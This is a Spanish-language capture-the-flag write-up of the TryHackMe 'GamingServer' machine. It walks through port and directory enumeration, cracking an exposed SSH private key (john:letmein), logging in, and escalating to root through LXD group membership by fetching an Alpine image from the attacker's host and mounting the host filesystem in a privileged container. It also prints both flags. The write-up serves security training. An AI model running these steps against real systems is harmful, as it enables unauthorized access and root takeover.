---
layout: writeup
title: GamingServer - TryHackMe
excerpt: "Para resolver GamingServer se realizó un reconocimiento inicial identificando servicios SSH y HTTP. Durante la enumeración se descubrió una clave privada expuesta en el servidor web, la cual fue crackeada para obtener acceso por SSH. Finalmente, se escalaron privilegios aprovechando la pertenencia al grupo LXD, creando un contenedor privilegiado que permitió acceder al sistema como root."
date: 2026-04-13
classes: wide
header:
  teaser: /assets/images/thm-writeup-gamingserver/gamingserver_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - SSH
  - Apache
  - Information Disclosure
  - Password Cracking
  - LXD
  - Containers
---

![Logo Máquina GamingServer](/assets/images/thm-writeup-gamingserver/gamingserver_logo.png)

Para resolver GamingServer se realizó un reconocimiento inicial identificando servicios SSH y HTTP. Durante la enumeración se descubrió una clave privada expuesta en el servidor web, la cual fue crackeada para obtener acceso por SSH. Finalmente, se escalaron privilegios aprovechando la pertenencia al grupo `LXD`, creando un contenedor privilegiado que permitió acceder al sistema como `root`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-gamingserver/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos: el puerto 22 ***SSH*** y el puerto 80 servidor ***Apache***.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más.

Primero, el puerto 22 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos credenciales válidas.

Después, está el puerto 80 servidor Apache al que accederemos mediante el navegador. Nos muestra una página que está en desarrollo llamada `House of Danak`.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-gamingserver/accesoServerApache.png)

Si vemos su código fuente, podemos ver un comentario hacia una persona llamada `john`.

![Código Fuente Página Principal](/assets/images/thm-writeup-gamingserver/códigoFuentePaginaPrincipal.png)

Para analizar más en detalle, vamos a hacer descubrimientos de directorios en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -t 100 -r
```

![Enumerar Gobuster servidor Apache](/assets/images/thm-writeup-gamingserver/gobusterServerApache.png)

Nos ha reportado varios directorios accesibles: `/uploads` y `/secret`. Al acceder al directorio `/uploads`, podemos ver diferentes archivos que no son muy relevantes para comprometer dicha máquina: `dict.lst`, `manifesto.txt` y `meme.jpg`.

```
http://<IP victima>/uploads/
```

![Directorio Uploads Apache](/assets/images/thm-writeup-gamingserver/directorioUploadsApache.png)

El archivo `meme.jpg` es una imagen que no muestra ninguna información.

```
http://<IP victima>/uploads/meme.jpg
```

![Archivo Meme Apache](/assets/images/thm-writeup-gamingserver/archivoMemeApache.png)

El archivo `manifesto.txt` se trata del propio manifiesto de un hacker. No contiene información que nos ayude a comprometer la máquina.

```
http://<IP victima>/uploads/manifesto.txt
```

![Archivo Manifesto Apache](/assets/images/thm-writeup-gamingserver/archivoManifestoApache.png)

El archivo `dict.lst` parece ser una lista de posibles contraseñas, lo guardamos para utilizarlo posteriormente en el proceso de cracking.

```
http://<IP victima>/uploads/dict.lst
```

![Archivo Dict Apache](/assets/images/thm-writeup-gamingserver/archivoDictApache.png)

Por último, vamos a acceder al directorio `/secret` del servidor web. Como podemos ver, encontramos un archivo llamado `secretKey`.

```
http://<IP victima>/secret/
```

![Directorio Secret Apache](/assets/images/thm-writeup-gamingserver/directorioSecretApache.png)

Dicho archivo `secretKey` contiene una clave privada para acceder mediante el servicio SSH. Lo guardamos para intentar posteriormente acceder al servicio SSH utilizando dicha clave.

```
http://<IP victima>/secret/secretKey
```

![Archivo SecretKey Apache](/assets/images/thm-writeup-gamingserver/archivoSecretKeyApache.png)

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a intentar acceder por el servicio SSH.

Primero, utilizamos la herramienta ***ssh2john*** para obtener el hash de dicha clave privada.

```bash
ssh2john secretKey > hash.txt
```

![ssh2john Hash](/assets/images/thm-writeup-gamingserver/ssh2johnHash.png)

Una vez hemos obtenido el hash, vamos a intentar crackearlo con el diccionario que hemos obtenido anteriormente (`dict.lst`).

```bash
john --format=SSH -w=dict.lst hash.txt
```

![Crackear Hash](/assets/images/thm-writeup-gamingserver/crackearHash.png)

Como podemos ver, hemos obtenido la contraseña de la clave privada. Con ella podemos acceder a través del servicio SSH con el usuario que encontramos anteriormente y dicha contraseña (`john:letmein`).

Antes de todo, vamos a darles permisos a dicha clave privada, ya que si no tiene los permisos correctos no podremos acceder.

```bash
chmod 600 secretKey
```

![Permisos SecretKey](/assets/images/thm-writeup-gamingserver/permisosSecretKey.png)

Luego, ya podemos acceder con dichas credenciales por el servicio SSH.

```bash
ssh -i secretKey john@<IP victima>
```

![Acceso SSH](/assets/images/thm-writeup-gamingserver/accesoSSH.png)

Por último, podemos obtener la flag del usuario (`a5c2ff8b9c2e3d4fe9d4ff2f1a5a6e7e`) que se encuentra en su directorio personal.

```bash
cat user.txt
```

![Flag User](/assets/images/thm-writeup-gamingserver/flagUser.png)

## Post-explotación

Ahora que tenemos acceso al equipo víctima, solo debemos de elevar nuestros privilegios al usuario `root`.

Si analizamos la máquina, podemos ver que el usuario `john` se encuentra en el grupo `lxd`, este grupo nos permite interactuar con contenedores LXD y, si está mal configurado, puede ser aprovechado para montar el sistema de archivos del host y escalar privilegios hasta `root`.

```bash
id
```

![Id John](/assets/images/thm-writeup-gamingserver/idJohn.png)

Para escalar privilegios hasta `root`, vamos a aprovechar que dicho usuario se encuentra en el grupo `lxd`. Para ello, primero en nuestra máquina atacante vamos a clonarnos un repositorio que contiene el archivo `alpine-v3.13-x86_64-20210218_0139.tar.gz` (sistema Linux Alpine comprimido para más tarde montarlo con el sistema de archivo de la máquina víctima).

```bash
git clone https://github.com/saghul/lxd-alpine-builder
```

![Clone Alpine](/assets/images/thm-writeup-gamingserver/cloneAlpine.png)

Compartimos dicho archivo hacia la máquina víctima mediante un servidor HTTP montado en python3.

```bash
python3 -m http.server 80
```

![Python3 HTTP](/assets/images/thm-writeup-gamingserver/python3HTTP.png)

En la máquina víctima, nos descargamos dicho archivo comprimido con la herramienta `wget`.

```bash
wget http://<IP atacante>/alpine-v3.13-x86_64-20210218_0139.tar.gz
```

![Wget Alpine](/assets/images/thm-writeup-gamingserver/wgetAlpine.png)

Luego, vamos a importar la imagen y crear un contenedor LXD privilegiado, montando el sistema de archivos del host dentro del mismo para poder acceder a él con permisos elevados.

```bash
lxc image import alpine-v3.13-x86_64-20210218_0139.tar.gz --alias myimage

lxc init myimage ignite -c security.privileged=true

lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true

lxc start ignite

lxc exec ignite /bin/sh
```

![Contenedor LXC](/assets/images/thm-writeup-gamingserver/contenedorLXC.png)

Como podemos ver, hemos montado dicho contenedor con permisos `root` en la ruta `/mnt/root/`. 

Por último, podemos obtener la flag de root (`2e337b8c9f3aff0c2b3e8d4e6a7c88fc`) del archivo `root.txt`, accediendo al sistema de archivos del host montado en la ruta anteriormente especificada.

```bash
cat /mnt/root/root/root.txt
```

![Flag Root](/assets/images/thm-writeup-gamingserver/flagRoot.png)

## Conclusión

En esta máquina se combinan varias técnicas, comenzando por la enumeración de un servidor web que expone información sensible, como una clave privada SSH. Mediante el uso de herramientas de cracking, se logra obtener la contraseña asociada, permitiendo el acceso inicial al sistema.

Finalmente, la escalada de privilegios se consigue aprovechando la pertenencia del usuario al grupo `lxd`, lo que permite crear un contenedor privilegiado y montar el sistema de archivos del host, obteniendo acceso completo como `root`.